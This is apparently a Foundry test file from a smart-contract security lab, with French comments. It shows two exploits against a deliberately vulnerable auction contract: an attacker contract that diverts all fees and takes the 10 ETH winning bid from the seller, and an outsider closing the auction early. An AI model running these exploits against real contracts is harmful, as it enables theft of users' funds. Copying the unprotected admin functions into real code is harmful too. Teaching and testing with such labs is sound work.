// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Test} from "forge-std/Test.sol";
import {AdminAuction} from "../../../src/auction/vulnerable/AdminAuction.sol";
import {AuctionHijacker, IAuctionAdmin} from "../../../src/attackers/AuctionHijacker.sol";

contract AccessControlTest is Test {
    AdminAuction auction;
    address seller = makeAddr("seller");
    address honest = makeAddr("honest");
    address attackerOwner = makeAddr("attackerOwner");

    function setUp() public {
        auction = new AdminAuction();
        vm.prank(seller);
        auction.createAuction("Tableau", 1 ether, 1 days);
    }

    // FAILLE 1 : n'importe qui detourne 100 % des frais vers lui.
    function test_Exploit_StealFees() public {
        // Un encherisseur honnete remporte l'enchere a 10 ETH
        vm.deal(honest, 10 ether);
        vm.prank(honest);
        auction.bid{value: 10 ether}(0);

        // L'attaquant detourne les frais a 100 % vers son contrat
        vm.prank(attackerOwner);
        AuctionHijacker hijacker = new AuctionHijacker(IAuctionAdmin(address(auction)));
        vm.prank(attackerOwner);
        hijacker.stealFees();

        // Il cloture lui-meme l'enchere (endAuction non protege)
        vm.prank(attackerOwner);
        hijacker.endAuctionNow(0);

        // Le vendeur ne touche RIEN, l'attaquant encaisse les 10 ETH
        assertEq(auction.pendingReturns(seller), 0);
        assertEq(auction.pendingReturns(address(hijacker)), 10 ether);

        vm.prank(attackerOwner);
        hijacker.withdraw();
        assertEq(address(hijacker).balance, 10 ether);
    }

    // FAILLE 2 : n'importe qui cloture avant endTime.
    function test_Exploit_AnyoneEndsEarly() public {
        vm.deal(attackerOwner, 1 ether);
        vm.prank(attackerOwner);
        auction.bid{value: 1 ether}(0); // mise plancher

        // attackerOwner n'est ni vendeur ni admin, et on est AVANT endTime
        vm.prank(attackerOwner);
        auction.endAuction(0); // aucune restriction -> reussit

        // L'enchere a ete cloturee par un tiers, trop tot : le vendeur est credite
        assertGt(auction.pendingReturns(seller), 0);
    }
}
